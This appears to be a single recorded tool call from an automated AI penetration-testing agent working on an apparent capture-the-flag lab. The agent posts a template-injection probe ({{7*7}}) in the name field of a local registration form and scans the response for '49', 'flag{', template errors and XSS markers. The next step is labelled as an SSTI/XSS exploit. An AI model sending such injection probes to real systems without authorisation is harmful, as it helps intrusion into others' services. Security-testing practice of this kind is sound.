# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 完成step1-\u003estep2-\u003estep3全链路重定向，检查step3响应体中是否出现49或payload回显","directly_call_identifier":"step3_ssti_probe_follow_to_step3","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: csrftoken=MhKxUDpLDQDxTw93inybaEeCGZP1xYXU","https":"auto","keyword":"49","method":"POST","post-params":"csrfmiddlewaretoken=9ivSIrfJJ8QqdaY7DxhRaZ8HoAh1bRqbLp5fsUukcOjNWwX0LKFSatc9UpWSyFdV\u0026name={{7*7}}\u0026password=SecurePass123!","redirect-times":5,"regexp-match":"49|\\{\\{7\\*7\\}\\}|flag\\{|TemplateSyntaxError|alert\\(","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32790/accounts/register/step1/"},"next_movements":[{"id":"step3_ssti_xss_exploit","op":"doing"}]}
```

